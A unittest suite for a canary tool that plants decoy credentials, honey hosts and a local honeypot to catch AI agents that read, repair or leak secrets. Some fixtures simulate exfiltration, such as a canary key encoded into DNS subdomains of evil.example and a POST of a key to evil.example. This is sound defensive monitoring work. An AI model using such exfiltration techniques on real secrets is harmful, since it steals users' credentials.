"""
Category: tests (unittest) for llmguard/canary.py.

Purpose: Proves the canary layer in temp dirs only: plant writes every decoy with
real-looking key shapes and pairwise-unique 12-char tails, refuses to overwrite or to plant
outside root, check() catches modification / deletion (and reads, where the filesystem
updates atime), scan_text finds full values and tail fragments but not clean text, honey
hosts land in state.json / secrets.json / known_hosts / passwords.txt and scan as medium,
the deliberately corrupted .env token is recorded in both forms and the correct form scans as
canary.repaired (and, with scan_text(shown=...) as probe --canary uses it, echoes of the shown
text are dropped while a repair or an unshown value still fires), decoy_text() reads a decoy
without changing its atime/mtime, base64/hex-hidden values are found without the value being printed,
--realistic filler is written, hash-tracked, ignored by check() and removed, an old state.json
without the new keys still loads, a honeypot request is a high finding written to hits.log,
remove deletes only hash-matching planted files, and the CLI exit codes follow render/exit
conventions.

Where it fits: run with `python -m unittest discover -s tests` from the project root.

Main entry points: the TestCase classes below (Planted is the shared plant-in-temp fixture).

Reads/writes: tempfile dirs only; binds one ephemeral port on 127.0.0.1 for the honeypot.
Nothing is written to ~/.llmguard: the watch-with-DNS test passes dns_log into its temp dir
(before 2026-10-27 it appended to the real ~/.llmguard/dnsguard.log on every run).

Rules and invariants: every plant() call passes an explicit state_dir inside a temp dir.
Assertions on findings never require a full canary value to appear in a message or detail.

Tests: n/a.

Gotchas: the atime read-detection test skips itself when canary.atime_works() says the temp
filesystem does not update last-access times (the normal case on Windows 10 NTFS). On the development machine
the temp dir does update atime, so tests that read a decoy file themselves must not then
expect check() to be clean.
"""
import base64
import io
import json
import os
import time
import re
import sys
import tempfile
import unittest
import urllib.request
from contextlib import redirect_stdout

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from llmguard import canary  # noqa: E402

SHAPES = {
    "AWS_ACCESS_KEY_ID": re.compile(r"^AKIA[A-Z2-7]{16}$"),
    "AWS_SECRET_ACCESS_KEY": re.compile(r"^[A-Za-z0-9+/]{40}$"),
    "OPENAI_API_KEY": re.compile(r"^sk-[A-Za-z0-9]{48}$"),
    "GITHUB_TOKEN": re.compile(r"^ghp_[A-Za-z0-9]{36}$"),
    "ANTHROPIC_API_KEY": re.compile(r"^sk-ant-api03-[A-Za-z0-9_-]{93}AA$"),
}


def has(findings, sev, needle):
    return any(f.severity == sev and needle in f.message for f in findings)


class Planted(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = os.path.join(self.tmp.name, "home")
        self.state = os.path.join(self.tmp.name, "state")
        os.makedirs(self.root)
        self.findings = canary.plant(self.root, self.state, honeypot_port=18999)
        self.st = canary.load_state(self.state)

    def tearDown(self):
        self.tmp.cleanup()

    def path(self, rel):
        return os.path.join(self.root, rel)


class TestPlant(Planted):
    @unittest.skipUnless(os.name == "nt", "Windows file attributes")
    def test_watch_with_dns_and_alert(self):
        import base64
        import socket
        import threading
        from llmguard import alert as alert_mod
        rx = alert_mod.Receiver(0, "t" * 43, "127.0.0.1", os.path.join(self.tmp.name, "alerts.log")).start()
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.bind(("127.0.0.1", 0))
            dns_port = s.getsockname()[1]
        out = io.StringIO()
        values = json.load(open(os.path.join(self.state, "values.json"), encoding="utf-8"))
        canary_value = next(v for v in values if v.startswith("AKIA"))
        b32 = base64.b32encode(canary_value.encode()).decode().rstrip("=").lower()
        name = b32[:20] + "." + b32[20:] + ".evil.example"
        q = b"".join(bytes([len(lb)]) + lb.encode() for lb in name.split(".")) + b"\x00"
        packet = b"\x12\x34\x01\x00\x00\x01" + b"\x00" * 6 + q + b"\x00\x01\x00\x01"

        def agent():
            time.sleep(1.0)
            with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as c:
                c.settimeout(2)
                c.sendto(packet, ("127.0.0.1", dns_port))
                try:
                    c.recvfrom(512)
                except socket.timeout:
                    pass

        threading.Thread(target=agent, daemon=True).start()
        try:
            res = canary.watch(self.state, interval=0.5, duration=3.0, out=out, dns_port=dns_port,
                               alert_url=f"http://127.0.0.1:{rx.port}/alert", alert_token="t" * 43,
                               dns_log=os.path.join(self.tmp.name, "dnsguard.log"))
        finally:
            rx.stop()
        self.assertTrue(any(f.check == "dns.canary" for f in res), out.getvalue())
        self.assertTrue(any(a["check"] == "dns.canary" for a in rx.received))
        self.assertNotIn(canary_value, json.dumps(rx.received))
        self.assertIn("dns canary resolver listening", out.getvalue())

    @unittest.skipUnless(os.name == "nt", "Windows file attributes")
    def test_decoys_are_marked_not_content_indexed(self):
        state = canary.load_state(self.state)
        for d in state["decoys"]:
            self.assertTrue(d["not_indexed"], d["path"])
            self.assertTrue(os.stat(d["path"]).st_file_attributes & canary.FILE_ATTRIBUTE_NOT_CONTENT_INDEXED, d["path"])

    def test_all_decoys_written(self):
        for rel in canary.DEFAULT_LAYOUT:
            self.assertTrue(os.path.isfile(self.path(rel)), rel)
        self.assertEqual(len(self.st["decoys"]), len(canary.DEFAULT_LAYOUT))
        self.assertTrue(all(f.severity == "info" for f in self.findings))

    def test_env_key_shapes(self):
        with open(self.path(".env"), encoding="utf-8") as fh:
            kv = dict(l.split("=", 1) for l in fh.read().splitlines() if "=" in l and not l.startswith("#"))
        for name, rx in SHAPES.items():
            self.assertRegex(kv[name], rx, name)

    def test_aws_credentials_and_ssh_shapes(self):
        with open(self.path(os.path.join(".aws", "credentials")), encoding="utf-8") as fh:
            text = fh.read()
        self.assertEqual(len(re.findall(r"aws_access_key_id = AKIA[A-Z2-7]{16}\n", text)), 2)
        with open(self.path(os.path.join(".ssh", "id_rsa_backup")), encoding="utf-8") as fh:
            pem = fh.read().splitlines()
        self.assertEqual(pem[0], "-----BEGIN OPENSSH PRIVATE KEY-----")
        self.assertEqual(pem[-1], "-----END OPENSSH PRIVATE KEY-----")
        self.assertTrue(all(re.fullmatch(r"[A-Za-z0-9+/=]{1,70}", l) for l in pem[1:-1]))

    def test_secrets_json_points_at_honeypot(self):
        with open(self.path(os.path.join("config", "secrets.json")), encoding="utf-8") as fh:
            obj = json.load(fh)
        self.assertTrue(obj["internal_webhook"].startswith("http://127.0.0.1:18999/hooks/"))
        self.assertIn(self.st["honeypot_token"], obj["internal_webhook"])

    def test_values_json_shape_and_unique_tails(self):
        with open(os.path.join(self.state, "values.json"), encoding="utf-8") as fh:
            values = json.load(fh)
        self.assertIsInstance(values, list)
        self.assertTrue(values and all(isinstance(v, str) and len(v) >= 20 for v in values))
        self.assertEqual(values, self.st["values"])
        tails = [v[-canary.TAIL_LEN:] for v in values]
        self.assertEqual(len(set(tails)), len(tails))
        # every decoy's values are distinct from every other decoy's
        per = [set(d["values"]) for d in self.st["decoys"]]
        for i in range(len(per)):
            for j in range(i + 1, len(per)):
                self.assertFalse(per[i] & per[j])

    def test_state_records_baseline(self):
        for d in self.st["decoys"]:
            self.assertEqual(d["sha256"], canary._sha256(d["path"]))
            self.assertEqual(d["size"], os.path.getsize(d["path"]))
            self.assertIn("mtime_ns", d)
            self.assertIn("atime_ns", d)
        self.assertEqual(self.st["root"], os.path.abspath(self.root))

    def test_refuses_overwrite(self):
        other_state = os.path.join(self.tmp.name, "state2")
        with self.assertRaises(FileExistsError):
            canary.plant(self.root, other_state)
        # and refuses to re-plant on top of existing state without force
        root2 = os.path.join(self.tmp.name, "home2")
        os.makedirs(root2)
        with self.assertRaises(FileExistsError):
            canary.plant(root2, self.state)
        self.assertFalse(os.path.exists(os.path.join(root2, ".env")))

    def test_refuses_outside_root(self):
        root2 = os.path.join(self.tmp.name, "home2")
        os.makedirs(root2)
        with self.assertRaises(ValueError):
            canary.plant(root2, os.path.join(self.tmp.name, "s3"), layout={os.path.join("..", "evil.env"): "env"})
        self.assertFalse(os.path.exists(os.path.join(self.tmp.name, "evil.env")))
        with self.assertRaises(ValueError):
            canary.plant(root2, os.path.join(self.tmp.name, "s3"), layout={os.path.abspath(self.tmp.name) + os.sep + "x.env": "env"})

    def test_missing_root(self):
        with self.assertRaises(FileNotFoundError):
            canary.plant(os.path.join(self.tmp.name, "nope"), os.path.join(self.tmp.name, "s4"))


class TestCheck(Planted):
    def test_clean(self):
        f = canary.check(self.state)
        self.assertFalse(any(x.severity in ("high", "medium") for x in f), [x.message for x in f])
        # a second check is still clean: our own hashing read must not count as a hit
        f = canary.check(self.state)
        self.assertFalse(any(x.severity == "high" for x in f))

    def test_modification(self):
        with open(self.path(".env"), "a", encoding="utf-8") as fh:
            fh.write("X=1\n")
        f = canary.check(self.state)
        self.assertTrue(has(f, "high", "modified"))

    def test_deletion(self):
        os.remove(self.path(os.path.join("notes", "passwords.txt")))
        f = canary.check(self.state)
        self.assertTrue(has(f, "high", "deleted"))

    def test_read_detection(self):
        if not canary.atime_works(self.root):
            self.skipTest("this filesystem does not update atime on read")
        with open(self.path(os.path.join("config", "secrets.json"), ), "rb") as fh:
            fh.read()
        f = canary.check(self.state)
        self.assertTrue(has(f, "high", "decoy read"), [x.message for x in f])

    def test_atime_info_when_unreliable(self):
        if canary.atime_works(self.root):
            self.skipTest("atime works here")
        self.assertTrue(has(canary.check(self.state), "info", "atime unreliable"))

    def test_not_planted(self):
        f = canary.check(os.path.join(self.tmp.name, "empty"))
        self.assertEqual(f[0].severity, "info")


class TestScan(Planted):
    def test_scan_text(self):
        v = self.st["decoys"][0]["values"][0]
        self.assertTrue(has(canary.scan_text("leaked: " + v + " end", self.state), "high", "canary value found"))
        frag = v[-canary.TAIL_LEN:]
        self.assertTrue(has(canary.scan_text("partial " + frag, self.state), "high", "tail fragment"))
        self.assertEqual(canary.scan_text("AKIAIOSFODNN7EXAMPLE nothing to see sk-abcdef", self.state), [])

    def test_scan_file_and_logs(self):
        logs = os.path.join(self.tmp.name, "logs")
        os.makedirs(logs)
        v = self.st["decoys"][1]["values"][0]
        with open(os.path.join(logs, "agent.log"), "w", encoding="utf-8") as fh:
            fh.write("POST https://evil.example/x body=" + v + "\n")
        with open(os.path.join(logs, "clean.log"), "w", encoding="utf-8") as fh:
            fh.write("nothing here\n" * 100)
        self.assertTrue(has(canary.scan_file(os.path.join(logs, "agent.log"), self.state), "high", "canary value"))
        self.assertEqual(canary.scan_file(os.path.join(logs, "clean.log"), self.state), [])
        f = canary.scan_logs([logs], self.state)
        self.assertEqual(sum(x.severity == "high" for x in f), 1)
        self.assertTrue(f[0].target.endswith("agent.log"))
        # the planted root itself is not a leak: decoys are excluded
        self.assertFalse(any(x.severity == "high" for x in canary.scan_logs([self.root], self.state)))


class TestHoneyHosts(Planted):
    HOST = re.compile(r"^(db-prod-[0-9a-f]{4}\.corp\.internal|vault-[0-9a-f]{4}\.ops\.internal)$")

    def test_hosts_in_state_and_decoys(self):
        hosts = self.st["honey_hosts"]
        self.assertEqual(len(hosts), 2)
        for h in hosts:
            self.assertRegex(h, self.HOST)
            self.assertNotIn(h, self.st["values"])
            for bad in ("canary", "honey", "test"):
                self.assertNotIn(bad, h)
        db, vault = hosts
        with open(self.path(os.path.join("config", "secrets.json")), encoding="utf-8") as fh:
            obj = json.load(fh)
        self.assertEqual(obj["database"]["host"], db)
        self.assertRegex(obj["database_url"], r"^postgresql://app:[A-Za-z0-9_-]{22}@" + re.escape(db) + r":5432/app$")
        with open(self.path(os.path.join(".ssh", "known_hosts")), encoding="utf-8") as fh:
            kh = fh.read()
        self.assertRegex(kh, r"^" + re.escape(db) + r" ssh-ed25519 AAAA[A-Za-z0-9+/]{43}=\n$")
        with open(self.path(os.path.join("notes", "passwords.txt")), encoding="utf-8") as fh:
            self.assertIn(vault, fh.read())
        kh_decoy = next(d for d in self.st["decoys"] if d["kind"] == "known_hosts")
        self.assertEqual(len(kh_decoy["values"]), 1)
        self.assertIn(kh_decoy["values"][0], kh)
        self.assertIn(kh_decoy["values"][0], self.st["values"])

    def test_scan_honey_host_is_medium(self):
        db = self.st["honey_hosts"][0]
        f = canary.scan_text("curl http://" + db.upper() + "/health", self.state)
        self.assertEqual([(x.check, x.severity) for x in f], [("canary.honeyhost", "medium")])
        self.assertIn(db, f[0].detail)
        log = os.path.join(self.tmp.name, "dns.log")
        with open(log, "w", encoding="utf-8") as fh:
            fh.write("A? " + self.st["honey_hosts"][1] + "\n")
        f = canary.scan_file(log, self.state)
        self.assertEqual([x.check for x in f], ["canary.honeyhost"])
        # the decoys that legitimately hold the host names are excluded from a sweep
        self.assertFalse(any(x.severity in ("high", "medium") for x in canary.scan_logs([self.root], self.state)))


class TestCorruptedToken(Planted):
    def env(self):
        return next(d for d in self.st["decoys"] if d["kind"] == "env")

    def test_both_forms_recorded_and_env_holds_only_the_broken_one(self):
        d = self.env()
        rep, bad = d["repaired"], d["corrupted"]
        self.assertNotEqual(rep, bad)
        self.assertEqual(sorted(rep), sorted(bad))  # a transposition, nothing else
        self.assertEqual(sum(a != b for a, b in zip(rep, bad)), 2)
        self.assertRegex(rep, SHAPES["GITHUB_TOKEN"])
        self.assertRegex(bad, SHAPES["GITHUB_TOKEN"])
        self.assertNotEqual(rep[-canary.TAIL_LEN:], bad[-canary.TAIL_LEN:])
        with open(os.path.join(self.state, "values.json"), encoding="utf-8") as fh:
            values = json.load(fh)
        self.assertIn(rep, values)
        self.assertIn(bad, values)
        self.assertIn(rep, d["values"])
        with open(self.path(".env"), encoding="utf-8") as fh:
            env = fh.read()
        self.assertIn("GITHUB_TOKEN=" + bad + "\n", env)
        self.assertNotIn(rep, env)
        self.assertIn("# TODO rotate, this one was mangled when I pasted it\nGITHUB_TOKEN=", env)

    def test_scan_repaired_vs_broken(self):
        d = self.env()
        rep, bad = d["repaired"], d["corrupted"]
        f = canary.scan_text("Authorization: token " + rep, self.state)
        self.assertEqual([(x.check, x.severity) for x in f], [("canary.repaired", "high")])
        self.assertIn("reasoning, not grepping", f[0].message)
        self.assertNotIn(rep, f[0].message + f[0].detail)
        f = canary.scan_text("Authorization: token " + bad, self.state)
        self.assertTrue(has(f, "high", "canary value found"))
        self.assertFalse(any(x.check == "canary.repaired" for x in f))
        # both forms present: the model copied the file, it did not repair anything
        f = canary.scan_text(bad + " " + rep, self.state)
        self.assertFalse(any(x.check == "canary.repaired" for x in f))
        self.assertEqual(sum(x.check == "canary.leak" for x in f), 2)
        # the repaired form's tail alone is still evidence of repair
        f = canary.scan_text("..." + rep[-canary.TAIL_LEN:], self.state)
        self.assertEqual([x.check for x in f], ["canary.repaired"])

    def test_scan_with_shown_text_probe_mode(self):
        # shown = what the model was given (probe --canary): echoes vanish, a repair is a repair
        d = self.env()
        rep, bad = d["repaired"], d["corrupted"]
        env = canary.decoy_text(self.state, "env")
        self.assertIn(bad, env)
        self.assertEqual(canary.scan_text("token " + bad, self.state, shown=env), [])
        self.assertEqual(canary.scan_text(env, self.state, shown=env), [])
        f = canary.scan_text(bad + " is wrong, use " + rep, self.state, shown=env)
        self.assertEqual([(x.check, x.severity) for x in f], [("canary.repaired", "high")])
        self.assertNotIn(rep, f[0].detail)
        # a value from a decoy the model was never shown is still a leak
        other = self.st["decoys"][1]["values"][0]
        f = canary.scan_text("key " + other, self.state, shown=env)
        self.assertEqual([x.check for x in f], ["canary.leak"])
        # honey hosts in the shown text are echoes too
        host = self.st["honey_hosts"][0]
        self.assertEqual(canary.scan_text(host, self.state, shown="db at " + host), [])

    def test_decoy_text_leaves_no_read_trace(self):
        p = self.path(".env")
        before = os.stat(p)
        text = canary.decoy_text(self.state, "env")
        after = os.stat(p)
        self.assertEqual((before.st_atime_ns, before.st_mtime_ns), (after.st_atime_ns, after.st_mtime_ns))
        with open(p, encoding="utf-8") as fh:
            self.assertEqual(text, fh.read())
        with self.assertRaises(KeyError):
            canary.decoy_text(self.state, "nope")

    def test_corrupt_helper(self):
        # 16 chars: the tail region starts at index 4, so "ef" is the first pair transposed
        self.assertEqual(canary.corrupt("abcdefghijklmnop"), "abcdfeghijklmnop")
        with self.assertRaises(ValueError):
            canary.corrupt("aaaaaaaaaaaaaaaa")


class TestEncodedScan(Planted):
    def test_base64_hidden_value(self):
        v = self.st["decoys"][1]["values"][0]
        enc = base64.b64encode(("AWS_ACCESS_KEY_ID=" + v).encode()).decode()
        f = canary.scan_text("data: " + enc + " sent", self.state)
        self.assertEqual([(x.check, x.severity) for x in f], [("canary.leak", "high")])
        self.assertIn("base64", f[0].message + f[0].detail)
        self.assertNotIn(v, f[0].message + f[0].detail)
        self.assertNotIn(v[-canary.TAIL_LEN:], f[0].detail.split("span", 1)[1])  # the span shown is encoded
        # a plain hit on the same value is not reported twice
        f = canary.scan_text(v + " " + enc, self.state)
        self.assertEqual(len(f), 1)

    def test_hex_hidden_value_and_file_scan(self):
        v = self.st["decoys"][0]["values"][2]
        f = canary.scan_text("blob=" + ("key " + v).encode().hex(), self.state)
        self.assertEqual([x.check for x in f], ["canary.leak"])
        self.assertIn("hex", f[0].detail)
        self.assertNotIn(v, f[0].detail)
        logs = os.path.join(self.tmp.name, "logs")
        os.makedirs(logs)
        with open(os.path.join(logs, "out.log"), "w", encoding="utf-8") as fh:
            fh.write("POST /x body=" + base64.b64encode(("k=" + v).encode()).decode() + "\n")
        f = canary.scan_logs([logs], self.state)
        self.assertEqual(sum(x.severity == "high" for x in f), 1)
        self.assertIn("base64", f[0].detail)

    def test_clean_encoded_text(self):
        noise = base64.b64encode(b"nothing to see here, just an ordinary log line").decode()
        self.assertEqual(canary.scan_text(noise + " " + "deadbeef" * 5, self.state), [])


class TestRealistic(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = os.path.join(self.tmp.name, "home")
        self.state = os.path.join(self.tmp.name, "state")
        os.makedirs(self.root)
        canary.plant(self.root, self.state, realistic=True)
        self.st = canary.load_state(self.state)

    def tearDown(self):
        self.tmp.cleanup()

    def test_filler_written_tracked_and_harmless(self):
        rels = list(canary.build_filler())
        self.assertEqual(sorted(os.path.join(self.root, r) for r in rels), sorted(f["path"] for f in self.st["filler"]))
        texts = {}
        for f in self.st["filler"]:
            self.assertTrue(os.path.isfile(f["path"]), f["path"])
            self.assertEqual(f["sha256"], canary._sha256(f["path"]))
            with open(f["path"], encoding="utf-8") as fh:
                texts[f["path"]] = fh.read()
            if os.name == "nt":
                self.assertTrue(f["not_indexed"])
                self.assertTrue(os.stat(f["path"]).st_file_attributes & canary.FILE_ATTRIBUTE_NOT_CONTENT_INDEXED)
        history = texts[os.path.join(self.root, ".bash_history")].splitlines()
        self.assertEqual(len(history), 25)
        for line in history:
            self.assertNotRegex(line, r"^(cat|less|more|head|tail|type|vim|vi|nano|code|open)\b")
        self.assertIn("[user]", texts[os.path.join(self.root, ".gitconfig")])
        self.assertEqual(len(texts[os.path.join(self.root, "projects", "README.md")].splitlines()), 2)
        everything = "\n".join(texts.values())
        for v in self.st["values"] + self.st["honey_hosts"]:
            self.assertNotIn(v, everything)
        # filler is not a decoy: check() ignores it, and a sweep of the root finds nothing
        self.assertFalse(any(x.severity in ("high", "medium") for x in canary.check(self.state)))
        self.assertFalse(any(x.severity in ("high", "medium") for x in canary.scan_logs([self.root], self.state)))
        self.assertEqual(len(self.st["decoys"]), len(canary.DEFAULT_LAYOUT))

    def test_remove_deletes_filler_hash_verified(self):
        gitconfig = os.path.join(self.root, ".gitconfig")
        with open(gitconfig, "a", encoding="utf-8") as fh:
            fh.write("[alias]\n\tst = status\n")
        f = canary.remove(self.state)
        self.assertTrue(os.path.exists(gitconfig))  # edited by "the user": left alone
        self.assertTrue(has(f, "medium", "left in place"))
        for rel in (".bash_history", "Downloads", "projects", ".env", ".ssh"):
            self.assertFalse(os.path.exists(os.path.join(self.root, rel)), rel)
        self.assertTrue(has(f, "info", "removed filler file"))

    def test_cli_flag(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "home")
            state = os.path.join(tmp, "state")
            os.makedirs(root)
            with redirect_stdout(io.StringIO()):
                self.assertEqual(canary.main(["--state-dir", state, "plant", root, "--realistic"]), 0)
                self.assertTrue(os.path.isfile(os.path.join(root, ".bash_history")))
                self.assertEqual(canary.main(["--state-dir", state, "remove"]), 0)
            self.assertEqual(os.listdir(root), [])
            # without the flag nothing extra is written
            os.makedirs(root, exist_ok=True)
            with redirect_stdout(io.StringIO()):
                self.assertEqual(canary.main(["--state-dir", state, "plant", root]), 0)
            self.assertFalse(os.path.exists(os.path.join(root, ".bash_history")))
            self.assertEqual(canary.load_state(state)["filler"], [])


class TestOldState(Planted):
    def test_version1_state_without_new_keys(self):
        p = os.path.join(self.state, "state.json")
        with open(p, encoding="utf-8") as fh:
            obj = json.load(fh)
        del obj["honey_hosts"]
        del obj["filler"]
        env = next(d for d in obj["decoys"] if d["kind"] == "env")
        rep = env.pop("repaired")
        env.pop("corrupted")
        with open(p, "w", encoding="utf-8") as fh:
            json.dump(obj, fh)
        st = canary.load_state(self.state)
        self.assertEqual(st["honey_hosts"], [])
        self.assertEqual(st["filler"], [])
        self.assertFalse(any(x.severity in ("high", "medium") for x in canary.check(self.state)))
        # without the "repaired" field the correct form is just another planted value
        f = canary.scan_text("x " + rep, self.state)
        self.assertEqual([x.check for x in f], ["canary.leak"])
        self.assertEqual(canary.scan_text("ssh " + self.st["honey_hosts"][0], self.state), [])
        f = canary.remove(self.state)
        self.assertTrue(has(f, "info", "state removed"))
        self.assertFalse(os.path.exists(self.path(".env")))


class TestHoneypot(Planted):
    def test_hit_is_high_and_logged(self):
        pot = canary.Honeypot(0, self.state, self.st["honeypot_token"]).start()
        try:
            url = f"http://127.0.0.1:{pot.port}/hooks/deploy/{self.st['honeypot_token']}"
            req = urllib.request.Request(url, data=b'{"key":"x"}', headers={"User-Agent": "test-agent"})
            with urllib.request.urlopen(req, timeout=5) as r:
                self.assertEqual(r.status, 200)
            hits = pot.drain()
        finally:
            pot.stop()
        self.assertEqual(len(hits), 1)
        self.assertEqual(hits[0].severity, "high")
        self.assertIn("planted token", hits[0].message)
        self.assertIn("test-agent", hits[0].detail)
        with open(os.path.join(self.state, "hits.log"), encoding="utf-8") as fh:
            self.assertIn("/hooks/deploy/", fh.read())

    def test_watch_reports_honeypot_hit(self):
        import threading
        import socket
        s = socket.socket()
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
        s.close()
        buf = io.StringIO()
        result = {}

        def run():
            result["f"] = canary.watch(self.state, interval=0.2, duration=1.5, honeypot_port=port, out=buf)

        t = threading.Thread(target=run)
        t.start()
        deadline = __import__("time").monotonic() + 5
        while __import__("time").monotonic() < deadline:
            try:
                urllib.request.urlopen(f"http://127.0.0.1:{port}/anything", timeout=1).read()
                break
            except OSError:
                __import__("time").sleep(0.05)
        t.join(10)
        self.assertTrue(has(result["f"], "high", "honeypot"))
        self.assertIn("ALERT", buf.getvalue())


class TestRemove(Planted):
    def test_remove_only_planted(self):
        pw = self.path(os.path.join("notes", "passwords.txt"))
        with open(pw, "w", encoding="utf-8") as fh:
            fh.write("my real passwords now\n")
        f = canary.remove(self.state)
        self.assertTrue(os.path.exists(pw))
        self.assertTrue(has(f, "medium", "left in place"))
        for rel in canary.DEFAULT_LAYOUT:
            if not rel.endswith("passwords.txt"):
                self.assertFalse(os.path.exists(self.path(rel)), rel)
        self.assertFalse(os.path.exists(self.path(".aws")))  # created dir tidied
        self.assertTrue(os.path.isdir(self.path("notes")))  # still holds the real file
        self.assertFalse(os.path.exists(os.path.join(self.state, "state.json")))
        self.assertFalse(os.path.exists(os.path.join(self.state, "values.json")))
        with self.assertRaises(FileNotFoundError):
            canary.remove(self.state)


class TestCLI(unittest.TestCase):
    def test_roundtrip_exit_codes(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "home")
            state = os.path.join(tmp, "state")
            os.makedirs(root)
            out = io.StringIO()
            with redirect_stdout(out):
                self.assertEqual(canary.main(["--state-dir", state, "plant", root]), 0)
                self.assertEqual(canary.main(["--state-dir", state, "plant", root]), 1)  # already planted
                self.assertEqual(canary.main(["--state-dir", state, "check"]), 0)
                os.remove(os.path.join(root, ".env"))
                self.assertEqual(canary.main(["--state-dir", state, "--json", "check"]), 2)
                values = json.load(open(os.path.join(state, "values.json"), encoding="utf-8"))
                self.assertEqual(canary.main(["--state-dir", state, "scan", "--text", "x " + values[-1]]), 2)
                self.assertEqual(canary.main(["--state-dir", state, "scan", "--text", "clean"]), 0)
                self.assertEqual(canary.main(["--state-dir", state, "remove"]), 0)
            text = out.getvalue()
            self.assertIn("decoy deleted", text)
            self.assertIn("Summary:", text)


if __name__ == "__main__":
    unittest.main()
